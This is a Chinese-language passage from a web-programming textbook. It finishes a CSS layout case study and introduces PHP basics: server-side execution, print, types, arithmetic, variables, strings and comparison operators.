<h1>Marty's Ultimate Page</h1> ...
</div>
</div>

<div id="calendar">...</div>
</body>
```

示例 4.52 为页面添加主部分以进行样式设置

应用于主部分和公告部分的样式必须谨慎选择。我们希望新主部分上有整体背景和边框。我们希望 main 内部的公告部分上有左外边距，这样外边距就不会移动边框。但是，用于将中央内容与右侧日历保持距离的右外边距，必须位于主部分而不是公告部分。如果放在公告部分，绿色背景和边框将向右延伸到日历下方。示例 4.53 显示了新的 CSS 样式。添加这些最终样式后，我们得到了原始截图中所需的外观。

```css
#main {
background-color: #ddfddd;
border: 2px solid black;
margin-right: 10em;
}
#announcements { margin-left: 8em; }
```

示例 4.53 主页面部分的新 CSS 样式

## 4.5.4 最终文件内容

在前面各部分的所有更改和代码之后，我们得到了最终文件 ultimate.html 和 ultimate.css，分别显示在示例 4.54 和示例 4.55 中。

```html
<!DOCTYPE html>
<html>
<!-- HTML code for Ultimate Frisbee case study page -->
<head>
<title>Ultimate Frisbee</title>
<link href="ultimate.css" type="text/css" rel="stylesheet" />
</head>
<body>
<div id="main">
<div id="news">
<h1>News</h1>
<ul>
<li>Ultimate frisbee declared an Olympic sport</li> ...
</ul>
</div>
<div id="announcements">
<h1>Marty's Ultimate Page</h1>
<p>Welcome to my ultimate page! Here we have news, ...</p>
<h2><span class="announcement">2008 College and HS Westerns</span></h2>
<p><img src="ultimate.jpg" alt="ultimate" />
<span class="firstword">College</span> Championships
will be in Boulder, CO...</p>
<h2><span class="announcement">Annual Members Meeting</span></h2>
<p><span class="firstword">The</span> Annual Members ...</p>
</div>
<div id="calendar">
<h1>Events</h1>
<ul>
<li><a href="">January</a></li>
<li><a href="">February</a></li>
...
<li><a href="">December</a></li>
</ul>
</div>
</body>
</html>
```

示例 4.54 极限飞盘页面代码 ultimate.html

```css
/* CSS styles for Ultimate Frisbee case study page */
body { font: 12pt "Tahoma", "Arial", sans-serif; }
.announcement {
    background-color: #0000cc; color: white;
}
#announcements {
    margin-left: 8em;
    padding: 0em 1em;
}
#announcements h2 { /* text inside h2 headings */
    border-bottom: 2px solid black;
    clear: right;
}
#announcements img {
    float: right; margin-left: 2em;
}
#calendar {
    background-color: #00eeee;
    border: 2px solid black;
    line-height: 1.5em;
    position: fixed;
    right: 1em;
    top: 1em;
    width: 8em;
}
#calendar ul { padding-left: 2em; }
.firstword { font-size: 32pt; } /* first word of h2 headings */
h1 {
    margin: 0em 0em 0.5em 0em;
    text-align: center;
}
#main {
    background-color: #ddffdd;
    border: 2px solid black;
    margin-right: 10em;
}
#news {
    float: left;
    font-size: smaller;
    margin-left: 1em;
    width: 8em;
}
#news > ul {
    list-style-type: none;
    padding-left: 0em;
}
#news li {
    background-color: #ffffcc;
    border: 3px solid #ffff88;
    margin-bottom: 1em;
    padding: 1em;
}
```




## 章节摘要

- HTML 文档中的块级元素按照从上到下的标准流进行布局。内联元素在块级元素内部按照从左到右、从上到下的顺序进行布局。
- CSS 盒模型描述了 HTML 元素所占据的区域。元素的盒子可以有可选的边框，边框内部是填充，边框外部是外边距。
- 填充和外边距以大小指定；边框具有厚度、颜色和样式。
- 可以为元素指定宽度和高度。内容的水平和垂直位置分别可以通过设置自动外边距或更改 `vertical-align` 属性来影响。
- 可以通过设置 `position` 属性为元素指定自定义位置。绝对位置指定周围区域内的特定偏移量。固定位置指定浏览器窗口内的偏移量。
- `display` 和 `visibility` 属性设置元素是显示为块级元素、内联元素，还是根本不显示。
- 浮动元素从正常文档流中提取出来，并推向页面的左侧或右侧角落。

## 参考资料

- CSS 规范和参考：
  - W3C CSS2 规范：http://www.w3.org/TR/REC-CSS2/
  - W3C Schools CSS2 参考：http://www.w3schools.com/css/css_reference.asp
  - W3Schools CSS 教程：http://www.w3schools.com/Css/default.asp
  - EchoEcho.Com 教程：http://www.echoecho.com/css.htm
  - Quirksmode 的 CSS：http://www.quirksmode.org/css/contents.html
  - CSS 特异性战争：
    - http://www.stuffandnonsense.co.uk/archives/css_specificity_wars.html
  - CSS 浮动理论：你应该知道的事，由 Smashing Magazine 发布：
    - http://www.smashingmagazine.com/2007/05/01/css-float-theory-things-you-should-know/
  - 由 Relatively Absolute 发布的 CSS 定位
    - http://www.456bereastreet.com/archive/2004/12/07/relatively-absolute/
  - 10 步学会 CSS 定位
    - http://www.barelyfitz.com/screencast/html-training/css/positioning/
  - 从零开始的网页设计：块级和内联元素
    - http://www.webdesignfromscratch.com/css-block-and-inline-cfm
  - CSS Zen Garden：
    - http://www.csszengarden.com/
  - Emma Alvarez 发布的网站管理员最实用的 50 条 CSS 技巧和工具
    - http://www.emmalvarez.com/2008/04/most-useful-50-css-tips-and-tools-for.html
  - 重置样式表：
    - http://meyerweb.com/eric/tools/css/reset/
  - 我应该使用表格进行布局吗？：
    - http://shouldiusetablesforlayout.com/

# 第 5 章 PHP

![](img/b9238616310716971170a44e5b96fc70_164_0.png)

## 简介

迄今为止，在编写网页的过程中，你可能曾希望 HTML 更像一种编程语言。许多页面包含大量冗余内容，这些内容必须在页面中多次复制粘贴。例如，你的页面可能有 10 个 div，包含几乎相同的格式和文本。遗憾的是，你本可以使用 for 循环或函数来捕获并消除冗余，却未能做到。页面之间也存在冗余，即网站中几个页面拥有相同的页眉或页脚区域，或以其他方式共享内容。HTML 本身无法以紧凑的方式表达这种相似性。

我们迄今所创建的页面的另一个缺点是，它们的内容是静态的，永远不会改变。能够创建动态网页非常有用，其内容会随着每次访问或在指定事件发生时而改变。例如，你可能希望有一个页面来统计它接收到的“点击”或访问次数。或者，你可能希望一个页面在底部显示一条随机引语，或在每次页面重新加载时显示不同的标题图片。

在本章中，我们将学习一种名为 PHP 的语言的基础知识，它使我们能够解决上述所有问题及更多问题。使用 PHP，你可以创建利用 Web 服务器上的数据和资源，并以动态方式向用户呈现的页面。

## 章节大纲

- 5.1 服务器端基础
- 5.1.1 Web 请求的生命周期
- 5.1.2 PHP 简介
- 5.2 PHP 基本语法
- 5.2.1 print 语句
- 5.2.2 类型
- 5.2.3 算术
- 5.2.4 变量
- 5.2.5 字符串
- 5.2.6 注释
- 5.2.7 布尔逻辑
- 5.2.8 控制语句
- 5.2.9 错误和调试
- 5.3 嵌入式 PHP
- 5.3.1 在 HTML 中嵌入 PHP
- 5.3.2 表达式块
- 5.4 高级 PHP 语法
- 5.4.1 函数
- 5.4.2 包含文件
- 5.4.3 数组
- 5.4.4 foreach 循环
- 5.4.5 文件 I/O
- 5.4.6 类和对象
- 5.5 案例研究：每日一词
- 5.5.1 索引页面
- 5.5.2 单词定义页面
- 5.5.3 最终文件内容

## 5.1 服务器端基础

在本节中，我们将简要讨论关于代码在 Web 服务器上如何运行以及编写动态服务器端网页意味着什么的一些背景信息。我们还将讨论 PHP 语言的历史及其背后的一般设计理念。

### 5.1.1 Web 请求的生命周期

当客户端浏览器从服务器请求一个简单的 .html 文件时，Web 服务器软件（如 Apache 或 IIS）从磁盘读取该文件，并通过网络连接将其内容发送回客户端。此类内容称为静态内容或固定内容。但你也见过非静态的页面。例如，如果两个人访问 http://www.facebook.com/home.php，他们会看到两个非常不同的页面。同一个 URL 如何显示两个完全不同的东西？服务器可以包含实际上是用各种语言（如 PHP、Java Server Pages (JSP) 或 Ruby）编写的程序的网页。当客户端从服务器请求 Web 程序（如 .php 文件）时，服务器的处理方式与静态内容不同。服务器读取程序文件并执行它。程序生成内容（通常是 HTML 文本）作为其输出。然后，此输出通过网络发送回客户端。此类 Web 内容称为动态内容，创建生成此类内容的程序的过程称为服务器端脚本。动态服务器端 Web 请求和响应的生命周期可以通过图 5.1 总结。

**动态内容**
由 Web 服务器在用户请求时即时生成的网页。

**服务器端脚本**
编写 PHP 文件等程序以生成动态内容。

![](img/b9238616310716971170a44e5b96fc70_166_0.png)

图 5.1 在 Web 服务器上运行的 PHP 脚本

如果你查看 Web 服务器上 Facebook 的 home.php 文件的源代码，你会看到一堆 PHP 变量、函数和语句。如果你在浏览器中查看 home.php 的源代码，你将只看到 HTML 代码。前者是服务器端程序，后者是它生成的 HTML 输出。理解两者的区别很重要。

许多 PHP 文件实际上是作为 HTML 代码和 PHP 程序代码的混合体编写的。当 Web 服务器处理此类文件时，PHP 代码会被运行，其输出会插入到周围的 HTML 中。这种 HTML 内部的代码混合体称为嵌入式代码。这允许页面的部分或全部内容在客户端发出 Web 请求时动态创建。

Web 程序在服务器上运行这一事实意味着，我们需要改变查看和测试代码的方式。如果你让浏览器打开硬盘上的 Web 程序（如 .php 文件），你将看不到程序的输出。相反，你可能会看到空白页面或不完整的文件。这是因为在本地查看文件时，文件是直接从硬盘读取到浏览器的，而不是由 Web 服务器软件处理和运行的。要正确查看，你需要将 Web 程序上传到合适的 Web 服务器，并将浏览器指向该 URL。

也可以在自己的计算机上通过安装 Apache 和 PHP 等产品来设置 Web 服务器，并以这种方式进行测试。

### 5.1.2 PHP 简介

PHP 是一种简单、高可用的服务器端 Web 编程语言。PHP 由丹麦程序员 Rasmus Lerdorf 于 1995 年创建，作为一种添加少量动态 con-



扩展到他的个人网页。该缩写最初代表 "Personal Home Page"。随后 PHP 被其他开发者采纳并扩展为今天的这种语言。在此过程中，缩写 PHP 被更改为代表 "PHP Hypertext Processor"。（没错；PHP 中的第一个 P 代表 PHP。它是一个递归缩写。）PHP 当前的网络主页是 http://www.php.net/，这是一个非常有用的网站，包含可下载的 PHP 安装程序、关于语言语法的详细文档，以及所有 PHP 类和函数的 API 规范。

![](img/b9238616310716971170a44e5b96fc70_167_0.png)

图 5.2 Rasmus Lerdorf，PHP 的创建者

PHP 是一种过程式语言，与 C 和 Perl（另一种脚本语言）有许多相似之处。PHP 是动态且弱类型的。它可用于许多流行的操作系统，例如 Windows、Mac OS X 和 Linux。PHP 在 Web 上极其流行且广泛；它目前是 Apache Web 服务器中安装最广泛的第 1 个附加模块。PHP 的简单性和广泛可用性是其最强大的两个优势，也是我们选择它作为本教材服务器端语言的两个原因。PHP 的其他优点包括完全免费、开源，并与各种服务器和架构具有广泛的兼容性。如果您想在家中进行自己的 PHP 编码和测试，PHP 也很容易安装在您自己的计算机上。（不过，有人说编程语言的成功完全取决于其创建者是否有胡须！请参阅参考文献部分，查看一些支持数据的链接。）

如果您之前已经学习过 Java、C、C++ 或类似语言，那么 PHP 的许多基本编程概念和语法对您来说会感觉很熟悉。由于本教材假设您之前学习过此类语言，我们将在本章中相对快速地介绍 PHP 的语法，除非它与您可能之前见过的内容有显著不同。

### 解释型

翻译为机器指令并即时执行，而不是提前编译。

然而，PHP 与您使用过的其他语言之间存在许多根本差异。PHP 源代码不是被编译，而是由 Web 服务器动态翻译和执行，即解释执行。PHP 的语法也比 Java 和 C 更宽松。它的数据类型更少且更松散，变量不需要声明，错误通常是静默的。

比类，因此它更多是一种过程式编程语言，而非面向对象语言。最后，与作为独立程序运行不同，大多数 PHP 代码包含在网页中，并与该页面的 HTML 内容集成。

PHP 推广了在 HTML 内容中嵌入代码的概念。因此，许多 PHP 程序看起来像 HTML 文档，只是在页面的各个地方注入了 for 循环和函数调用。

### 自我检查

- 1. 静态 Web 内容和动态 Web 内容有什么区别？哪种是 PHP 代码？
- 2. 哪台计算机运行 PHP 代码？PHP 代码在 Web 页面发送到用户计算机之前还是之后运行？
- 3. 编译型语言和解释型语言有什么区别？PHP 是哪种？

## 5.2 PHP 基本语法

示例 5.1 是我们的第一个 PHP 程序示例。其代码将保存到带有 .php 扩展名的文件中，例如 hello.php。所示输出是在用户浏览器中查看的生成网页上将出现的内容。

```
<?php
print "Hello, world!";
?>
```

你好，世界！

示例 5.1 第一个 PHP 程序

回顾本章前面的内容，服务器端程序必须通过 Apache 或 Microsoft IIS 等 Web 服务器软件查看才能看到其输出。图 5.3 中的两张截图说明了这一点。左图显示如果您从本地硬盘在浏览器中查看页面，页面的样子。右图显示通过 Web 服务器查看时同一程序的样子。

![](img/b9238616310716971170a44e5b96fc70_168_0.png)

图 5.3 在本地查看的 PHP 输出（不佳）和在服务器上查看的 PHP 输出（良好）

从技术上讲，此 PHP 程序的输出是一个 HTML 页面，其全部内容是消息 "Hello, world!"。PHP 程序的一般语法如示例 5.2 所示。

```
<?php
statements;
?>
```

示例 5.2 PHP 程序语法模板

前面的 PHP 页面在我们的浏览器中显示，但它不是一个有效的 HTML 页面。其全部内容是 "Hello, world!"，没有 <!DOCTYPE> 或 <html> 和 <body> 标签等等。我们可以插入额外的 print 语句来输出这些标签，但有一种更好的方法。PHP 最强大的功能之一是 PHP 代码可以嵌入到常规 HTML 内容中。PHP 页面一般语法的更准确描述如示例 5.3 所示。

HTML 内容

```
<?php
statements;
?>
```

HTML 内容

示例 5.3 嵌入式 PHP 内容语法模板

特殊标签 `<?php` 和 `?>` 可以被视为模式切换器。一个页面可以包含任意数量的这些 PHP 块。PHP 块外的任何代码都被视为普通 HTML 文本，但块内的任何代码都被视为 PHP 代码。当 Web 服务器在将 PHP 页面发送回您的浏览器之前进行处理时，它会查找页面中的任何 `<?php ... ?>` 块，并执行其中的 PHP 代码。这些 PHP 块的输出将插入到 HTML 中，在页面的该位置。一旦所有 PHP 块都已执行并且它们的输出已插入页面，完整的页面文本将发送回您的浏览器。

前一个 Hello World 程序的有效 HTML 版本（利用混合 PHP 和 HTML）如示例 5.4 所示。它看起来与前一个示例相同，但其输出将通过 W3C HTML 验证器。我们将在后面关于嵌入式 PHP 的部分更详细地探讨混合 PHP 与 HTML。

```
<!DOCTYPE html>
<html>
<head>
<title>My First PHP Page</title>
</head>
<body>
<p>
<?php
print "Hello, world!";
?>
</p>
</body>
</html>
```

你好，世界！

示例 5.4 带有有效 HTML 的 PHP 程序

从样式角度来看，了解如何正确缩进与 HTML 代码混合的 PHP 代码可能有点令人困惑。我们的约定是：每次打开新 HTML 标签时（打开 `<?php` 标签时除外）增加缩进，每次打开新的 PHP 开始 { 大括号时增加缩进，并在标签结束或遇到 } 大括号时减少缩进。

### 5.2.1 print 语句

任何编程语言中最基本的任务之一是生成输出。在 PHP 中，这是通过 print 语句完成的。（还有一个 echo 语句表现相同，但我们觉得 print 更熟悉，因此我们的示例不会使用 echo。）其语法如示例 5.5 所示。示例 5.6 演示了几个 print 语句。

```
print "text";
```

示例 5.5 print 语句语法模板

与本章将展示的所有 PHP 语法一样，print 语句只有放在 PHP 块内才会执行。如果放在外面，代码本身将被显示；单词 "print" 将出现在页面上，连同要打印的文本。这可能不是您想要的。

```
<!DOCTYPE html>
<html>
<head>
<title>My First PHP Page</title>
</head>
<body>
<p>
<?php
print "Hello, World!\n";
print "Escape \'characters\' are the same as in Java!\n";
print "You can have
line breaks in a string\n";
print 'A string can use "single-quotes". It\'s cool!';
?>
</p>
</body>
</html>
```

你好世界！转义 "字符" 与 Java 中相同！你可以在字符串中有换行 字符串可以使用 "单引号"。很酷！

示例 5.6 print 语句

查看示例 5.6 的输出时，您可能会好奇为什么所有文本都出现在同一行，尽管有几个 print 语句，每个语句末尾都有显式的 \n 换行符。请记住，PHP 代码的输出直接插入到 HTML 文本中，然后被视为 HTML 的一部分。和您回忆的那样，浏览器在页面布局 HTML 时大多会忽略空白。如果我们在浏览器中查看页面源代码，我们会看到示例 5.7 中显示的文本。

```
<!DOCTYPE html>
<html>
<head>
<title>My First PHP Page</title>
</head>
<body>
<p>
Hello World!
Escape "characters" are the same as in Java!
You can have
line breaks in a string
A string can use "single-quotes". It's cool!
</p>
</body>
</html>
```

示例 5.7 查看 PHP 输出的源代码

如果我们希望每个字符串都出现在自己的一行上，我们就必须用某种 HTML 标签将它们包围起来以实现该效果，例如将每个放入自己的段落中，使用 <p>，插入


使用 <br /> 手动换行，或将整个 PHP 块放在 <pre> 块中。如示例 5.8 所示。

```
<!DOCTYPE html>
<html>
<head><title>My First PHP Page</title></head>
<body>
<?php
print "<p>Hello, World!</p>\n";
print "<p>Escape \'characters\' are the same as in Java!</p>\n";
print "<p>You can have
line breaks in a string</p>\n";
print '<p>A string can use "single-quotes". It\'s cool!</p>';
?>
</body>
</html>
```

你好，世界！

Escape '字符' 与 Java 中相同！

你可以在字符串中
换行

字符串可以使用 '单引号'。这很酷！

### 示例 5.8 带段落标签的打印语句

当然，有人可能会问我们为什么要使用 PHP，因为可以直接将这些文本段落作为 HTML 放入页面中。从技术上讲，我们不需要 PHP 来生成这个页面：其内容不是动态的，也不依赖任何服务器端数据。当将打印语句与变量以及后面各节中看到的其他语句混合使用时，打印语句更有用。

## 5.2.2 类型

PHP 是一种弱类型语言，但 PHP 中的每个值仍然都有类型。PHP 的基本类型如表 5.1 所示。这些类型之一的值，或计算此类值的一组操作，称为表达式。在接下来的各节中，我们将看到几个示例表达式及其执行时计算的结果。

| 类型 | 描述 | 示例 |
|---|---|---|
| int | 整数 | 42, -17 |
| float a.k.a. double | 实数 | 3.14, 2.4e-6 |
| boolean a.k.a. bool | 逻辑值 | TRUE, FALSE |
| string | 文本字符串 | "Hello there", 'how are you' |
| array | 基于 0 的索引元素列表 | |
| object | 状态和行为的封装 | |
| NULL | 对象的缺失 | |

你可以通过*类型转换*手动在类型之间进行转换，不过这通常不是必需的。类型转换是一种强制类型转换，在 PHP 中通过将所需类型写在要转换的值前面来实现。当 float 值转换为 int 时，它们会向下取整。当 string 值转换为数值类型时，如果可能，它们会转换为等效数字，否则转换为 0。类型转换优先级较高，仅适用于其直接相邻的项，除非使用了额外的括号。表 5.2 显示了几个类型转换示例。

| 表达式 | 结果 |
|---|---|
| (int) 2.71 | 2 |
| (int) "2.71" | 2 |
| (float) "2.71" | 2.71 |
| (int) "billybob" | 0 |
| (int) 3 / 2 | 1.5 |
| (int) (3 / 2) | 1 |

不妨先说明，PHP 也有一些与检查类型相关的函数。*函数* 很像其他语言中的方法或过程；它们是可执行的命名语句组。有些函数可以接受称为*参数*的值，这些值会影响其行为。在 PHP 中，通过编写函数名，并在括号内用逗号分隔所需的参数值来执行（或*调用*）函数，语法如示例 5.9 所示。与其他语言一样，函数可以返回结果值。

```
name(value, ..., value);
```

### 示例 5.9 调用函数的语法模板

`gettype` 函数以字符串形式返回给定值的类型。还有一组 `is_type` 函数，根据值是否属于给定类型来返回*布尔*值，例如 `is_float`，如果传递给它的值是 float 类型则返回 TRUE，否则返回 FALSE。表 5.3 演示了这两种函数。

| 表达式 | 结果 |
|---|---|
| gettype(2.71) | "float" |
| gettype(42) | "int" |
| gettype("42") | "string" |
| is_string("hello") | TRUE |
| is_int(3.14) | FALSE |

### 表 5.3 gettype 和 is_type 示例

在本章剩余部分中，我们将探讨许多其他有用的内置函数，以及如何定义自己的函数。

## 5.2.3 算术

PHP 支持其他类 C 语言中常见的一组算术运算符，用于创建数学表达式。表 5.4 列出了这些运算符。

| 运算符 | 描述 |
|---|---|
| + | 加法 |
| - | 减法，一元取负 |
| * | 乘法 |
| / | 除法 |
| % | 取模 |

### 表 5.4 算术运算符

PHP 的运算符遵循预期的优先级规则，例如先计算乘法结果，再计算加法结果。当 int 和 float 组合时，结果为 float。与 Java 或 C 不同，当两个整数相除时，结果可能是实数。表 5.5 中的表达式演示了这些规则。

| 表达式 | 结果 |
|---|---|
| 1 + 2.5 | 3.5 |
| 3 / 2 | 1.5 |

### 表 5.5 算术表达式

PHP 拥有多个数学函数。可以直接在代码中使用它们，无需任何导入语句。表 5.6 列出了这些函数的一个子集。还有几个数学常量用于表示有用的值，例如 π 和欧拉常数，如表 5.7 所示。表 5.8 演示了使用数学函数的几个表达式。

每当需要查找内置 PHP 函数的文档时，我们只需在 Google 中搜索"php"加上函数名，即可在 php.net 上找到它们。例如，Google 查询"php sqrt"会直接带你进入 php.net 关于 sqrt 函数的参考页面。

| 函数 | 描述 |
|---|---|
| abs(n) | 绝对值 |
| ceil(n), floor(n) | 向上取整（进位）和向下取整（舍去） |
| cos(a), sin(a), tan(a) | 给定角度（弧度）的余弦、正弦、正切 |
| log(n), log10(n) | 自然对数（或任意底对数），以及以 10 为底的对数 |
| min, max(a, b, ...) | 一组值中的最小值或最大值 |
| pow(base, exp) | 幂运算 |
| rand(), rand(min, max) | 指定范围内的随机整数（包含边界） |
| round(n), round(n, digits) | 将数字四舍五入到最接近的整数或小数位 |
| sqrt(n) | 平方根 |

### 表 5.6 数学函数

| 常量 | 描述 |
|---|---|
| M_PI | π，3.14159265...，圆周长与直径之比 |
| M_E | e，2.7182818...，自然对数的底数 |
| M_LN2 | log_e 2，即 0.693147... |

### 表 5.7 数学常量

| 表达式 | 结果 |
|---|---|
| round(3.5) | 4 |
| min(17, 9) | 9 |
| abs(ceil(-3.2)) | 3 |
| max(7.8, 2, 5, round(7.6)) | 8 |
| sqrt(pow(3, 2) + pow(4, 2)) | 5 |

### 表 5.8 数学函数表达式

## 5.2.4 变量

与大多数编程语言一样，PHP 支持将求值表达式的结果存储到*变量*中。PHP 中的变量名始终以 $ 符号开头。通过为变量赋值来声明变量。变量声明的语法如示例 5.10 所示。示例 5.11 中的代码声明了多种类型的几个变量。

```
$name = expression;
```

### 示例 5.10 变量声明/赋值的语法模板

```
$user_name = "billg";
$age = 16;
$drinking_age = $age + 5;
$php_rocks = TRUE;
$drinking_age = "maybe younger overseas";
```

### 示例 5.11 变量声明

如果尝试使用未赋值的变量，将使用默认值 0、0.0、空字符串或空数组。程序将继续运行，但引用未声明的变量被视为无效，如果这样做，将引发一个 `notice`（警告消息）。

变量的类型不会被显式声明。变量可以存储任何类型的值。事实上，变量可以在程序运行时更改类型，例如前面代码中的 `$drinking_age` 变量，它最初存储整数，但后来存储字符串。

PHP 支持用于向变量赋值和修改变量中存储值的标准运算符集。这些运算符列于表 5.9 中。

| 运算符 | 描述 |
| --- | --- |
| = | 赋值 |
| += | 相加并赋值 |
| -= | 相减并赋值 |
| *= | 相乘并赋值 |
| /= | 相除并赋值 |
| %= | 取模并赋值 |
| .= | 连接字符串并赋值 |
| ++ | 自增 |
| -- | 自减 |

### 表 5.9 修改/赋值运算符

通常，当一个变量赋值给另一个变量时，它会存储该变量值的副本。变量之间没有任何关联。但是，变量也可以通过在赋值前加上 `&` 符号来存储对其他变量的引用。`reference variable` 只是原始变量的别名或指针。修改引用也会修改原始变量。

```
$age = 16;
$alias = &$age;    # $alias refers to $age
$alias++;          # $age now stores 17
```

参数和返回值也可以是引用。我们将在本章后面探讨按引用传递参数。

## 5.2.5 字符串

PHP 中的字符串用 " 引号或 ' 撇号字符括起来。（两者之间有一个区别，稍后讨论）。字符串可以包含常见的转义序列，例如用于换行的 \n 和用于反斜杠的 \\。字符串也可以跨多行。示例 5.12 声明了两个字符串变量。




$str1 = "Joe Biden";
$str2 = "Sarah Palin";

### 示例 5.12 声明字符串变量

与其他语言一样，字符串的字符与从第一个字符开始从 0 开始的称为 *索引* 的整数相关联。示例 5.12 中的字符串 `$str1` 包含 9 个字符（包括空格）。与这些字符关联的索引如表 5.10 所示。

### 表 5.10 字符串 $str1（值为 "Joe Biden"）的字符索引

| 索引 | 0 | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 |
|---|---|---|---|---|---|---|---|---|---|
| 字符 | J | o | e | | B | i | d | e | n |

你可以通过写出字符串名称后跟方括号中的索引来访问字符串的单个字符。（这与 PHP 用于访问数组元素的语法相同，稍后将介绍。）你可以将字符串传递给 `strlen` 函数来查找字符串中的字符数，`strlen` 是 PHP 中许多有用的字符串操作函数之一。字符串的最后一个字符的索引始终比字符串长度小 1。表 5.11 显示了从 `$str1` 访问字符的几个表达式。

### 表 5.11 索引表达式

| 表达式 | 结果 |
|---|---|
| `$str1[0]` | "J" |
| `$str1[3]` | " " |
| `$str1[8]` | "n" |
| `strlen($str1)` | 9 |
| `$str1[strlen($str1) - 1]` | "n" |

你可以混合使用字符串和数字，PHP 会根据需要将字符串转换为数字。例如，`1 + "2"` 生成 `int` 值 3。PHP 还可以转换以数字开头的字符串，忽略其后的任何字符。例如，`"2 live crew" + 5` 生成 7。如果字符串没有等效的数值，则使用 0。例如，`1 + "hello"` 生成 1。

### 表 5.12 字符串连接运算符

| 运算符 | 描述 |
|---|---|
| . | 字符串连接 |

在 PHP 中，`+` 运算符始终用于数值加法，从不用于连接字符串。PHP 相反地使用 `.` 运算符执行字符串连接。点连接运算符的优先级与 `+` 和 `-` 相同，因此当遇到这些运算符的混合时，将从左到右求值。表 5.13 显示了字符串加法和连接的几个示例。

### 表 5.13 字符串连接和加法

| 表达式 | 结果 |
| :--- | :--- |
| `1 + "2"` | `3` |
| `1 + "3 french hens"` | `4` |
| `1 . "2"` | `"12"` |
| `1 + "not a number"` | `1` |
| `1 + 3 + "5" + 7 + 9` | `25` |
| `1 . 3 . "5" . 7 . 9` | `"13579"` |
| `1 + 3 . "5" . 7 + 9` | `466` |
| `(1 + 3) . "5" . (7 + 9)` | `"4516"` |

PHP 拥有大量用于操作字符串的函数，这并不奇怪，因为它被广泛用于文本处理。表 5.15 显示了一个部分列表，表中还有许多未显示的函数。PHP 有一种“厨房水槽”式的方法，开发者发现有用时会将大量函数添加到语言中。表 5.14 演示了几个字符串函数。

如我们在前一节关于数学函数的内容中所提到的，了解这些字符串函数的参数和其他信息的最简单方法是在 php.net 上查找，方法是搜索“php”加上函数名，或在浏览器地址栏中输入“php.net/functionname”。你可以访问 http://php.net/strings 查找完整的函数列表。

### 表 5.14 字符串函数表达式

| 表达式 | 结果 |
| :--- | :--- |
| `strlen("Hello there!")` | `12` |
| `strtoupper("How are you?")` | `"HOW ARE YOU?"` |
| `str_replace("be", "B", "to be or not to be")` | `"to B or not to B"` |
| `trim(" hulk smash! ")` | `"hulk smash!"` |
| `strrev(strtolower("BOOYAH!"))` | `"!hayboob"` |
| `htmlspecialchars("<p>Wow!</p>")` | `"&lt;p&gt;Wow!&lt;/p&gt;"` |
| `ord("A")` | `65` |
| `chr(66)` | `"B"` |
| `sprintf("%s %08d", "hi", 90210)` | `" hi 00090210"` |

### 表 5.15 字符串函数

| 函数 | 描述 |
| :--- | :--- |
| strlen(s) | 返回字符串的长度 |
| strtoupper(s), strtolower(s) | 将字符串大写或小写 |
| trim(s), ltrim(s), rtrim(s) | 移除字符串边缘的空白字符 |
| strstr(haystack, needle), strrchr(h, n) | 搜索字符串（haystack）以查看它是否从开头（strstr）或结尾（strrchr）包含另一个字符串（needle） |
| substr(s, start), substr(s, start, length) | 由起始索引和长度指定的字符串子部分 |
| str_replace(s, from, to) | 将一个子字符串的所有出现替换为另一个 |
| explode(delim, s), implode(delim, a), str_split(s) | 将字符串拆分为数组并重新组合 |
| strcmp(s1, s2), strcasecmp(s1, s2) | 比较两个字符串 |
| str_shuffle(s) | 随机重新排列字符串中的字母 |
| strrev(s) | 反转字符串 |
| htmlspecialchars(s) | 将字符转换为 HTML 实体引用以出于安全考虑 |
| ord(c), chr(n) | 在 ASCII 值和字符之间转换 |
| str_pad(s, length) | 将字符串填充至指定长度 |
| str_repeat(s, times) | 通过重复另一个字符串生成字符串 |
| printf(format, ...) | 使用 C 风格 printf 语法打印格式化字符串 |
| sprintf(format, ...), sscanf(f, format, ...) | 返回格式化字符串或从字符串读取数据 |
| similar_text(s1, s2) | 返回两个字符串之间的共同字符数 |
| levenshtein(s1, s2) | 返回两个字符串之间的编辑距离（从一个字符串转换为另一个字符串必须添加/删除/更改的字符数） |

## 解释字符串

PHP 通过其解释字符串，使格式化包含变量值的字符串变得容易。*解释字符串* 是指可以在其中写入变量名的字符串，当程序运行时，这些变量的值将被插入到字符串中。用 " 引号括起来的 PHP 字符串会自动解释。（用 ' 撇号括起来的字符串不被解释。）例如，"hello, $user_name!" 将打印为

**解释字符串**
在其中直接写入变量值的字符串，这些值将在程序运行时插入。

hello, billg！变量可以选择用 {} 括起来，如果你希望将变量直接放在字符串中的其他字母字符旁边，这很有用。表 5.16 显示了使用示例 5.11 中的变量的几个解释字符串示例及其打印输出。

### 表 5.16 解释字符串

| 解释字符串 | 打印时的外观 |
| :--- | :--- |
| "$user_name is $age years old." | billg is 16 years old. |
| '$user_name is $age years old.' | $user_name is $age years old. |
| "Happy $aget h birthday!" | 错误：未定义的变量 $aget h |
| "Happy {$age}th birthday!" | Happy 16th birthday! |

解释字符串使从变量值构建复杂字符串变得容易。这符合 PHP 使文本处理简单便捷的设计理念。

重要的是要理解 PHP 页面是无状态的。也就是说，如果你在页面的 PHP 代码中声明一个变量，当 Web 服务器为特定 Web 请求构建和显示该页面时，该变量是活动的，然后它会被丢弃。下次查看页面，或当其他用户稍后访问同一页面时，过去访问的变量值将不会被记住。如果你希望在服务器上跨多次页面加载或访问持久化的长期状态，我们需要将数据保存到某个位置，例如文件。我们将在本章后面讨论如何做到这一点。

## 5.2.6 注释

PHP 支持三种不同的注释语法。它有预期的 C 风格 // 单行注释和 /* ... */ 多行注释，还有一种以 # 开头的第二种单行注释样式。这种注释样式在多种其他语言中使用，例如许多汇编语言和 Perl。我们更喜欢 # 注释样式的简洁性，并将在我们的示例中使用它。

```
# single-line comment
// single-line comment
/*
multi-line comment
*/
```

### 示例 5.13 注释语法模板

## 5.2.7 布尔逻辑

PHP 的逻辑类型称为 boolean，也可称为 bool。有两个布尔字面量值：TRUE 和 FALSE。首选的大小写是全大写，但可以用任何大小写编写，例如 True 或 false。打印或与其他值组合时，TRUE 求值为 1，FALSE 求值为 "" 或 0。PHP 的逻辑运算符如表 5.18 所示。

== 和 != 运算符在比较值时忽略类型。因此，使用 == 比较时，int 可以等于 float 或 string。但是 === 和 !== 运算符会考虑类型；=== 只有在其操作数是完全相同类型的等效值时才会求值为 TRUE。这四个运算符都能正确处理字符串和其他内置类型（包括数组），但它们不会对对象执行深度比较。表 5.17 演示了这一差异。





| 表达式 | 结果 |
|---|---|
| 42 == "42" | TRUE |
| 42 == 42.0 | TRUE |
| 42 === "42" | FALSE |

### 表 5.17 相等性测试表达式

| 运算符 | 描述 |
|---|---|
| == | 相等性测试（忽略类型） |
